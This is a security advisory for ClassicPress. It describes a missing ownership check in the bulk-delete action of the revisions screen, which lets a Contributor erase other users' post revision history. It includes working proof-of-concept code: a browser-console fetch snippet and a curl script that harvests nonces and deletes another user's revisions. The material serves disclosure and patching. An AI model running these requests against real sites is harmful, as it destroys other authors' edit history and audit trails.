---
title: Missing parent check in wp-admin/revisions-list.php bulk-delete lets Contributors erase the revision history of posts they cannot edit
summary: A Contributor can pass the revisions screen's check with a draft of their own, then bulk-delete the revision history of any other post on the site.
ghsa: GHSA-5fv2-259g-m524
repo: ClassicPress/ClassicPress
severity: high
cwes: [CWE-639]
ecosystem: packagist
packages:
  - { name: classicpress/classicpress, affected: '2.6.0, 2.7.0, 2.7.1, 2.7.2, 2.7.3, 2.7.4', patched: 2.8.0 }
fixes:
  - https://github.com/ClassicPress/ClassicPress/commit/5513fa604c8ddd72af144cfedfcbd51afd0e79e2
credits:
  - { login: Hunter-Sploit, role: reporter }
  - { login: KTS915, role: remediation_developer }
  - { login: lissy93, role: analyst }
  - { login: NotAFlightRisk, role: finder }
  - { login: nvshmn, role: finder }
  - { login: mattyrob, role: coordinator }
  - { login: xxsimoxx, role: finder }
  - { login: mattyrob, role: remediation_developer }
  - { login: mattyrob, role: remediation_reviewer }
  - { login: Hunter-Sploit, role: remediation_verifier }
timeline:
  - { date: 2026-10-04, event: reported }
  - { date: 2026-10-04, event: triaged }
  - { date: 2026-10-11, event: reported, note: by us as GHSA-xcc3-qp9c-x58p }
  - { date: 2026-12-09, event: patched }
  - { date: 2026-12-09, event: released, note: 2.8.0 }
  - { date: 2026-12-09, event: published }
links:
  - { label: 2.8.0 release, url: 'https://github.com/ClassicPress/ClassicPress-release/releases/tag/2.8.0' }
---

## Summary

ClassicPress 2.6.0 added `wp-admin/revisions-list.php`, a screen for deleting post revisions. It checks your capabilities against the `post_parent` in the URL, then deletes whatever `revision_ids[]` arrive in the same request without asking whether those revisions belong to that parent. A Contributor opens a draft they own, which passes the check, keeps the nonce the page hands them, swaps in revision ids from someone else's post, and all of them are deleted. Medium severity, Contributor-level, integrity only: the edit history of every post on the site is destroyable, and nothing is read and no post, page, media, user or option is deleted.

## Details

Target: ClassicPress develop @ `232994e` (2.7.3+dev). Fresh install, default configuration, no plugins.

The data flow, request to sink: the screen does one capability check and it keys off `post_parent` from the query string (`revisions-list.php:19-21`), so a Contributor passes by putting their own draft's id there. The bulk branch (`revisions-list.php:48-56`) then reads `revision_ids[]` from that same request and hands each one to `wp_delete_post_revision()` inside `CP_Post_Revisions_List_Table::process_bulk_action()` (`class-cp-post-revisions-list-table.php:136-144`), which never compares them to `$post_id`. There is no parent, no `current_user_can` and no ownership test in that loop.

```php
// src/wp-admin/revisions-list.php:19-21
if ( ! current_user_can( 'read_post', $post_id ) || ! current_user_can( 'edit_post', $post_id ) || ! current_user_can( 'delete_post', $post_id ) ) {
	wp_die( __( 'Sorry, you are not allowed to review these revisions.' ) );
}
```

```php
// src/wp-admin/revisions-list.php:48-56
} elseif ( $_GET['action'] === 'bulk-delete' && ! empty( $_GET['revision_ids'] ) ) {
	$revision_ids = array_map( 'absint', $_GET['revision_ids'] );
	...
	check_admin_referer( 'bulk-revisions-list' );
	$list_table->process_bulk_action();
}

// src/wp-admin/includes/class-cp-post-revisions-list-table.php:136-144
case 'bulk-delete':
	$revision_ids = array_map( 'absint', $_GET['revision_ids'] );
	foreach ( $revision_ids as $revision_id ) {
		wp_delete_post_revision( $revision_id );
	}
```

Neither guarded nonce closes the gap, because neither action names an object. `revisions-list` is minted in `revision.php:107` with no post id in the action string, so a nonce earned on your own post validates for any parent; `bulk-revisions-list` comes from `wp_nonce_field( 'bulk-' . plural )` in `WP_List_Table::display_tablenav()` (`class-wp-list-table.php:1449`) where `plural` defaults to the screen base (`:153-154`). Both nonces are earned legitimately by viewing content the attacker does own, so no admin action, no XSS and no CSRF is involved.

The single-delete branch nine lines above does it right, which shows the correct pattern was sitting in the same file:

```php
// src/wp-admin/revisions-list.php:46-47
check_admin_referer( 'delete_revision_' . $revision_id );
wp_delete_post_revision( $revision_id );
```

A nonce minted for one revision and aimed at another is refused with 403. Only the bulk path skips this.

Nothing rescues it further down: `wp_delete_post_revision()` is an unguarded primitive that only asks `wp_get_post_revision()` for a type check (`includes/revision.php:390-392`), while core maps `delete_post` on a revision to `do_not_allow` (`capabilities.php:74`, case `delete_post`, and `:101-104`), so the one check that would authorize deleting a specific revision is never consulted here. That same type guard bounds the blast radius: posts, pages and attachments in the list survive untouched.

Two details worth flagging so the defect is not misread. The success message counts submitted ids, not real deletes (`revisions-list.php:121`), so "3 revisions permanently deleted." prints even when nothing went away and passing a post id reports a delete that did not happen; verify in the database, never on screen. And the REST revisions controller still checks `delete_post` on the parent and then on the revision before deleting (`class-wp-rest-revisions-controller.php`, `delete_item_permissions_check()`), so REST refuses exactly this request while the admin bulk path allows it.

Suggested fix for maintainers: bind the delete loop to the authorized parent, skip any id whose `post_parent` is not `$post_id`, and mirror the nonce style of the single-delete branch.

## Proof of concept

Two accounts are needed, on any install with default configuration:

```
atk_contributor:  Contributor (edit_posts, delete_posts; no rights on
                  anyone else's content). This is the attacker.
victim_author:    Author. Owns the target post.
```

In the test install the victim's post has revisions 10, 11, 12 and 13, and the attacker's own draft has revision 18; on another install the numbers differ but the steps are the same. The screen never lists a post's newest revision, the compare view excludes it, so only 10, 11 and 12 are listable and therefore deletable, and revision 13 survives every attempt.

### Browser console

Log in as the Contributor, open your own draft and edit it once so it has a revision, then open your own compare screen (`/wp-admin/revision.php?revision=` followed by one of your own revision ids) and click the "Go to list of revisions" link top right. That list page renders a `revisions-filter` form that already holds your `post_parent` and both nonces. This snippet reads those values from the page and sends the same four parameters the page's own bulk form sends, with the ids swapped for another user's:

```js
const own = document.querySelector('form#revisions-filter input[name="post_parent"]').value;
const nonce = document.querySelector('form#revisions-filter #_wpnonce').value;
const q = new URLSearchParams({post_parent: own, action: 'bulk-delete', _wpnonce: nonce});
[10, 11, 12].forEach(id => q.append('revision_ids[]', id));
const r = await fetch('/wp-admin/revisions-list.php?' + q, {credentials: 'include'});
console.log(r.status, (await r.text()).includes('permanently deleted'));
```

Response: HTTP 200 and `true`, with a green notice reading "3 revisions permanently deleted." As `victim_author`, open the target post and click Browse next to Revisions: the three earlier revisions are gone, only 13 is listed. Re-run the same snippet with `post_parent` set to the victim's post id instead of your own and you get HTTP 500 with "Sorry, you are not allowed to review these revisions." The list is protected, the delete loop is not.

### Curl (same steps)

Point the host at your own install, and use revision ids from your own database; the numbers below are the test install's.

```bash
# 1. session login (cookie stored in $JAR)
JAR=/tmp/cp-rev-cookies.txt
curl -s -c $JAR http://127.0.0.1:18090/wp-login.php -o /dev/null
curl -s -b $JAR -c $JAR -o /dev/null -d 'log=atk_contributor' \
  --data-urlencode 'pwd=<contributor password>' -d 'wp-submit=Log+In' \
  -d 'testcookie=1' http://127.0.0.1:18090/wp-login.php

# 2. generic nonce from your own revision screen
curl -s -b $JAR -c $JAR \
  'http://127.0.0.1:18090/wp-admin/revision.php?revision=18' -o rev.html
LIST=$(grep -o 'revisions-list\.php?post_parent=[0-9]*\(&amp;\|&#038;\)_wpnonce=[a-f0-9]*' \
  rev.html | head -1 | sed -e 's/&amp;/\&/g' -e 's/&#038;/\&/g')

# 3. bulk nonce from your own list page
curl -s -b $JAR -c $JAR "http://127.0.0.1:18090/wp-admin/$LIST" -o own.html
NONCE=$(grep -o 'id="_wpnonce" name="_wpnonce" value="[a-f0-9]*"' own.html \
  | head -1 | grep -o '[a-f0-9]\{10\}')

# 4. positive: your parent, your nonce, their revision ids (expect 200)
curl -s -b $JAR -G 'http://127.0.0.1:18090/wp-admin/revisions-list.php' \
  --data-urlencode 'post_parent=17' --data-urlencode 'action=bulk-delete' \
  --data-urlencode "_wpnonce=$NONCE" --data-urlencode 'revision_ids[]=10' \
  --data-urlencode 'revision_ids[]=11' --data-urlencode 'revision_ids[]=12' \
  -o out.html
grep -o '[0-9]* revisions\? permanently deleted\.' out.html

# 5. contrast: forged nonce on the same request (expect 403, nothing lost)
curl -s -b $JAR -G 'http://127.0.0.1:18090/wp-admin/revisions-list.php' \
  --data-urlencode 'post_parent=17' --data-urlencode 'action=bulk-delete' \
  --data-urlencode '_wpnonce=deadbeef42' --data-urlencode 'revision_ids[]=13' \
  -o bad.html
```

Step 4 prints `3 revisions permanently deleted.` and step 5 answers 403 with "The link you followed has expired", with revision 13 still present. Two more contrasts, both on the same session: the object gate itself holds when reading, `revisions-list.php?post_parent=9&_wpnonce=<nonce from step 2>` returns 500 with "Sorry, you are not allowed to review these revisions.", and passing a post id instead of a revision id still prints a delete message while the post row survives.

Persistent-state proof, straight from the database:

```sql
SELECT ID, post_parent FROM cp_posts
WHERE post_type='revision' AND post_parent=9;
-- 13  |  9        (only the newest, never listed; 10, 11, 12 are gone)
```

## Impact

Any account that can edit at least one post of its own can destroy the revision history of every post on the site. Contributor is the practical floor: on your own draft `read_post`, `edit_post` and `delete_post` all pass, and no relationship to the victim's content is needed for the deletion half, because that half is never checked.

Revisions are the only copy of what a post said before it was edited and the record of who changed what and when. Once they are gone an overwritten passage cannot be recovered from the site, an earlier state cannot be shown or rolled back, and a content dispute cannot be settled from history. WordPress core treats this as an audit trail it refuses to let anyone delete (trac #43709, "Allowing the client to delete revisions breaks the 'audit trail' functionality. This is not allowed in WordPress."). The attacker does not need to know which post a revision belongs to, only which ids exist: they are sequential integers shared across the posts table, so a range of guesses deletes every revision it hits.

Impacted: every site running ClassicPress 2.6.0 or later with more than one user, specifically the authors and editors whose history is destroyed and the site owner who loses the recovery path. No administrator is involved in any step, and there is no confidentiality or availability effect.

## Our report

The ClassicPress revisions screen (`wp-admin/revisions-list.php`) checks the current user's capabilities against the `post_parent` named in the request, but its `bulk-delete` action then deletes whatever `revision_ids[]` the request contains without checking that those revisions belong to that post. Any logged-in user who can edit and delete one of their own posts can therefore permanently delete the revision history of any other post on the site.

Any user with `edit_post` and `delete_post` on a single post (an Author, under default roles) can destroy the revision history of arbitrary posts and pages, including other users' and administrators' content, by naming their revision ids, which are sequential and enumerable. The live post isn't deleted, but revision history is how earlier content is recovered, so this is targeted, irreversible data loss across the authorization boundary. The single-revision `delete` action shares the same missing check, but is harder to reach because its nonce is bound to each revision id.

## Our proof of concept

Reproduced on a default ClassicPress 2.7.3 install. "author1" has the Author role and owns only post 7; admin-owned post 4 holds revisions 5 and 6. Every step below runs as author1:

1. Open `revision.php?revision=8` (a revision of author1's own post 7) and follow its "List of Revisions" link to obtain the list nonce.
2. Open `revisions-list.php?post_parent=7&_wpnonce=<list nonce>` and read the bulk-action nonce from the form.
3. Request `revisions-list.php?action=bulk-delete&post_parent=7&_wpnonce=<bulk nonce>&revision_ids[]=5&revision_ids[]=6`.

The request returns 200 and revisions 5 and 6 are gone, though author1 has no rights over post 4. The capability gate at the top of the handler only validates `post_parent` (post 7, which author1 owns). `CP_Post_Revisions_List_Table::process_bulk_action()` then loops over the submitted ids calling `wp_delete_post_revision()`, which does no capability check of its own. The bulk nonce is a static `bulk-revisions-list` action nonce, so it is CSRF protection only and doesn't tie the request to post 7's revisions.
